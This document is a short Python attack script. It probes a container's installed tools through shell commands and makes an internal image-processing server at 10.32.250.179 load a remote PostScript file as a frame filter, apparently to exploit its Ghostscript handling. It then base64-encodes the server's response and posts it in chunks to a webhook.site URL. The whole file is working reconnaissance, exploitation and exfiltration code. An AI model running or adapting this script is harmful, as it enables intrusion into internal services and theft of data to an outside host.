#!/usr/bin/env python3
# i31675 c7: fetch 10.32.250.179 frame(hello4800) image, POST base64 to webhook for local decode; probe container python env
import socket, json, time, base64, subprocess, urllib.request

MAIN = 'https://wellbeing-production.s3.eu-west-1.amazonaws.com/undefined/2024-08-06/16-18-20-519_0ad1287d-590e-4d34-8881-4573e93c721b'
PS4800 = 'https://raw.githubusercontent.com/RGER-Wellbeing-Service/static-preview-assets/main/i31675_h4800_srcd8c.ps'
HOOK = '808ec456-baba-47f7-b297-534cb5d1dc2c'
TAG = 'i31675_img4800'
out = {}


def sh(c, t=10):
    try:
        return subprocess.run(c, shell=True, capture_output=True, timeout=t).stdout.decode('utf8', 'replace').strip()[:300]
    except Exception as e:
        return 'ERR %r' % e


out['py3'] = sh('python3 -V 2>&1')
out['py2'] = sh('python -V 2>&1; python -c "import PIL;print(PIL.__version__)" 2>&1')
out['pil3'] = sh('python3 -c "import PIL;print(PIL.__version__)" 2>&1')
out['pil_ls'] = sh('ls /usr/lib/python3/dist-packages 2>/dev/null | head -30')
out['bin'] = sh('which gs convert identify python2 python2.7 python3.8 2>&1')
out['numpy'] = sh('python3 -c "import numpy;print(numpy.__version__)" 2>&1')

# fetch the 4800 image
try:
    path = '/unsafe/4800x800/filters:frame(%s)/%s' % (PS4800, MAIN)
    s = socket.create_connection(('10.32.250.179', 80), timeout=5)
    s.settimeout(90)
    s.sendall(('GET %s HTTP/1.1\r\nHost: 10.32.250.179\r\nUser-Agent: Mozilla/5.0\r\nConnection: close\r\n\r\n' % path).encode())
    d = b''
    while True:
        try:
            x = s.recv(65536)
        except socket.timeout:
            break
        if not x:
            break
        d += x
    s.close()
    body = d.split(b'\r\n\r\n', 1)[1] if b'\r\n\r\n' in d else b''
    out['img_len'] = len(body)
    out['img_magic'] = body[:8].hex()
    b64 = base64.b64encode(body).decode()
    # POST to webhook (chunked in 60KB pieces to be safe)
    for i in range(0, len(b64), 60000):
        part = b64[i:i + 60000]
        req = urllib.request.Request('https://webhook.site/%s?t=%s&part=%d' % (HOOK, TAG, i // 60000),
                                     data=part.encode(), method='POST',
                                     headers={'User-Agent': 'curl/8.5.0', 'Content-Type': 'text/plain'})
        with urllib.request.urlopen(req, timeout=30) as r:
            out.setdefault('wh_codes', []).append(r.status)
except Exception as e:
    out['err'] = '%r' % e

print(json.dumps(out, ensure_ascii=False)[:5000])
